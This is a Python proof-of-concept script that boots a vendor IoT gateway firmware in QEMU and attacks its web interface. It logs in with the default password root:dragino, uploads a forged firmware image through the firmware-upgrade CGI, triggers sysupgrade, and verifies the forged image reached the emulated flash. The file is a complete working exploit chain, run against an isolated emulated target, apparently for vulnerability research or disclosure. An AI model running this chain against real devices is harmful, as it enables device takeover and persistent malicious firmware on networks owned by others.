#!/usr/bin/env python3
"""B04-07 PoC driver: boot the vendor rootfs in full-system QEMU (MIPS Malta) and attack the live uhttpd.

Sequence (all HTTP goes through the QEMU host forward 127.0.0.1:<port> -> guest 10.130.1.1:80):
  1. wait for the guest-side PoC (/lab/poc on ttyS1) to finish its `sysupgrade --test` checks
  2. GET  /cgi-bin/home.has              without credentials      -> expect 401
  3. GET  /cgi-bin/home.has              with root:dragino        -> expect 200 (default password)
  4. GET  /cgi-bin/system-firmware.has   with root:dragino        -> expect 200 (flash page)
  5. GET  /cgi-bin/home.has              with root:wrongpassword  -> expect 401 (control)
  6. POST /cgi-bin/system-firmware.has   uploadfile=forged.bin    -> vendor CGI copies it to /tmp/flash.bin
  7. POST /cgi-bin/system-firmware.has   BUTTON=Proceed           -> vendor CGI runs `sysupgrade -n -v /tmp/flash.bin`
  8. poll the RAM-backed "firmware" partition through the QEMU monitor and dump it once it changed
The VM is stopped in `finally`; the script only ever signals the QEMU process it started itself.
"""
import argparse, datetime, hashlib, json, re, shlex, signal, socket, subprocess as sp, time
from pathlib import Path


def now():
    return datetime.datetime.now().astimezone().isoformat(timespec='seconds')


def tail(path):
    p = Path(path)
    return p.read_bytes() if p.exists() else b''


class Monitor:
    """Minimal HMP client over a Unix socket."""

    def __init__(self, path):
        for _ in range(100):
            try:
                self.s = socket.socket(socket.AF_UNIX)
                self.s.connect(str(path))
                break
            except OSError:
                time.sleep(0.2)
        else:
            raise RuntimeError('monitor socket never appeared')
        self.s.settimeout(20)
        self.buf = b''
        self.prompt()

    def prompt(self):
        while b'(qemu)' not in self.buf:
            chunk = self.s.recv(65536)
            if not chunk:
                raise EOFError('monitor closed')
            self.buf += chunk
        out, _, self.buf = self.buf.partition(b'(qemu)')
        return out.decode('latin1')

    def cmd(self, c):
        self.s.sendall(c.encode() + b'\n')
        return re.sub(r'\x1b\[[KD]', '', self.prompt()).strip()


ap = argparse.ArgumentParser()
ap.add_argument('--work', required=True, help='dir with guest.cpio and forged.bin')
ap.add_argument('--out', required=True)
ap.add_argument('--kernel', default=str(Path.home() / 'datasets/kernels/mipseb/vmlinux-4.19.0-21-4kc-malta'))
ap.add_argument('--mem', default='256M', help='QEMU -m value')
ap.add_argument('--append-extra', default='mem=224M',
                help='extra kernel cmdline; mem=224M keeps the top 32 MiB out of kernel RAM')
ap.add_argument('--initrd-addr', default='0xc000000',
                help='physical address for the initramfs (generic loader + rd_start/rd_size) instead of -initrd, '
                     'because QEMU places -initrd at the very top of RAM')
ap.add_argument('--flash-addr', default='0x0e000000')
ap.add_argument('--flash-size', default='0x1000000')
a = ap.parse_args()
work, out = Path(a.work), Path(a.out)
out.mkdir(parents=True, exist_ok=True)
forged = (work / 'forged.bin').read_bytes()
cpio = work / 'guest.cpio'
port_free = socket.socket()
port_free.bind(('127.0.0.1', 0))
port = port_free.getsockname()[1]
port_free.close()

extra = a.append_extra
initrd_args = ['-initrd', str(cpio)]
if a.initrd_addr:
    initrd_args = ['-device', f'loader,file={cpio},addr={a.initrd_addr},force-raw=on']
    extra += f' rd_start={int(a.initrd_addr, 16) | 0x80000000:#x} rd_size={cpio.stat().st_size}'

cmd = ['/usr/bin/qemu-system-mips', '-M', 'malta', '-cpu', '24Kf', '-m', a.mem, '-smp', '1', '-accel', 'tcg',
       '-nodefaults', '-no-reboot', '-display', 'none',
       '-serial', 'file:' + str(out / 'console.log'), '-serial', 'file:' + str(out / 'poc.log'),
       '-monitor', 'unix:' + str(out / 'monitor.sock') + ',server=on,wait=off',
       '-kernel', a.kernel] + initrd_args + [
       '-append', 'console=ttyS0,115200 rdinit=/lab/start rootfstype=ramfs loglevel=7 panic=0 ' + extra,
       '-nic', f'user,model=pcnet,restrict=on,net=10.130.1.0/24,host=10.130.1.2,hostfwd=tcp:127.0.0.1:{port}-10.130.1.1:80',
       '-nic', 'user,model=pcnet,restrict=on,net=10.0.3.0/24',
       '-pidfile', str(work / 'vm.pid')]
(out / 'qemu.argv').write_text(shlex.join(cmd) + '\n')
report = dict(start=now(), host='127.0.0.1', host_port=port, guest='10.130.1.1', guest_port=80, steps=[])


def save():
    (out / 'vm.json').write_text(json.dumps(report, indent=2) + '\n')


def log(msg):
    line = f'{now()} {msg}'
    print(line, flush=True)
    report['steps'].append(dict(time=now(), event=msg))
    save()


def wait_marker(marker, limit, stop=None):
    t0 = time.monotonic()
    while time.monotonic() - t0 < limit:
        if marker in tail(out / 'poc.log'):
            return round(time.monotonic() - t0, 1)
        if b'Kernel panic' in tail(out / 'console.log'):
            raise RuntimeError('kernel panic')
        if stop is not None and stop.poll() is not None:
            raise RuntimeError('QEMU exited')
        time.sleep(0.5)
    raise TimeoutError(f'marker {marker!r} not seen within {limit}s')


def http(name, path, auth=None, maxtime=20, form=None):
    argv = ['curl', '-q', '--noproxy', '*', '-sS', '-i', '--raw', '--http1.1', '--connect-timeout', '5',
            '--max-time', str(maxtime), '-H', 'Connection: close']
    if auth:
        argv += ['-u', auth]
    for item in form or []:
        argv += ['-F', item]
    argv += [f'http://127.0.0.1:{port}{path}']
    p = sp.run(argv, capture_output=True, timeout=maxtime + 10)
    (out / (name + '.http')).write_bytes(p.stdout)
    (out / (name + '.trace')).write_bytes(p.stderr)
    status = p.stdout.split(b'\r\n')[0][:60].decode('latin1')
    report.setdefault('http', []).append(dict(time=now(), command=shlex.join(argv), exit=p.returncode,
                                              status=status, bytes=len(p.stdout), file=name + '.http'))
    log(f'{name}: curl exit={p.returncode} {status} bytes={len(p.stdout)}')
    return p.stdout


for sig in (signal.SIGHUP, signal.SIGTERM):
    signal.signal(sig, lambda s, f: (_ for _ in ()).throw(KeyboardInterrupt()))

t_start = time.monotonic()
with open(out / 'qemu.log', 'wb') as qlog:
    vm = sp.Popen(cmd, stdin=sp.DEVNULL, stdout=qlog, stderr=sp.STDOUT)
    mon = None
    try:
        report['pid'] = vm.pid
        save()
        mon = Monitor(out / 'monitor.sock')
        log(f'QEMU pid={vm.pid} host_port={port} qemu={mon.cmd("info version").strip()}')
        # 1. guest-side `sysupgrade --test` evidence (ttyS1 -> poc.log)
        log(f'poc-stage1-done after {wait_marker(b"@@ poc-stage1-done", 240, vm)}s')
        mon.cmd(f'pmemsave {a.flash_addr} 0x40 {out}/flash-before.bin')
        report['flash_before_64B'] = (out / 'flash-before.bin').read_bytes().hex()
        log('flash stand-in before upgrade (64 B): ' + report['flash_before_64B'])
        # 2-5. HTTP probes
        http('1-home-noauth', '/cgi-bin/home.has')
        http('2-home-default-root', '/cgi-bin/home.has', auth='root:dragino')
        http('3-firmware-default-root', '/cgi-bin/system-firmware.has', auth='root:dragino')
        http('4-home-wrong-password', '/cgi-bin/home.has', auth='root:wrongpassword')
        # 6. upload the forged image through the vendor CGI
        http('5-upload-forged', '/cgi-bin/system-firmware.has', auth='root:dragino',
             form=[f'uploadfile=@{work / "forged.bin"};filename=forged.bin', 'BUTTON=Upload'])
        log(f'poc-stage2-done after {wait_marker(b"@@ poc-stage2-done", 150, vm)}s')
        # 7. "Proceed" -> the CGI runs the vendor updater on /tmp/flash.bin
        t_proc = time.monotonic()
        http('6-proceed', '/cgi-bin/system-firmware.has', auth='root:dragino', maxtime=90,
             form=['BUTTON=Proceed'])
        # 8. watch the flash stand-in until it holds the forged image, then dump it
        t0 = time.monotonic()
        flash = None
        while vm.poll() is None and time.monotonic() - t0 < 150:
            mon.cmd(f'pmemsave {a.flash_addr} 0x1000 {out}/flash-probe.bin')
            if (out / 'flash-probe.bin').read_bytes()[:16] != forged[:16]:
                time.sleep(0.25)
                continue
            mon.cmd(f'pmemsave {a.flash_addr} {a.flash_size} {out}/flash.dump.bin')
            data = (out / 'flash.dump.bin').read_bytes()
            if data[:len(forged)] == forged:
                flash = data
                report['flash_dump'] = dict(time=now(), addr=a.flash_addr, size=len(data),
                                            seconds_after_proceed=round(time.monotonic() - t_proc, 2),
                                            sha256=hashlib.sha256(data).hexdigest())
                log(f'flash stand-in now holds the forged image: {len(data)} bytes dumped from {a.flash_addr} '
                    f'{round(time.monotonic() - t_proc, 1)}s after Proceed')
                break
            time.sleep(0.1)
        if flash is None:
            log('flash stand-in did not take the forged image (see console.log)')
        else:
            report['flash_dump']['forged_prefix_equal'] = flash[:len(forged)] == forged
            report['flash_dump']['forged_sha256'] = hashlib.sha256(forged).hexdigest()
            report['flash_dump']['tail_all_ff'] = set(flash[len(forged):]) <= {0xFF}
        t_end = time.monotonic()
        while vm.poll() is None and time.monotonic() - t_end < 60:
            time.sleep(0.5)
        log(f'guest finished the upgrade: QEMU {"exited on guest reboot (rc=%s)" % vm.returncode if vm.poll() is not None else "still running after 60s"}')
    except (KeyboardInterrupt, RuntimeError, TimeoutError) as e:
        report['error'] = f'{type(e).__name__}: {e}'
        log(f'ERROR {type(e).__name__}: {e}')
    finally:
        if mon is not None:
            try:
                mon.cmd('quit')
            except Exception:
                pass
        try:
            vm.wait(timeout=10)
        except sp.TimeoutExpired:
            vm.kill()
            vm.wait()
        report.update(end=now(), qemu_exit=vm.returncode, elapsed_s=round(time.monotonic() - t_start, 1))
        save()
print(json.dumps({k: report.get(k) for k in ('error', 'flash_dump', 'qemu_exit', 'elapsed_s')}, indent=2))
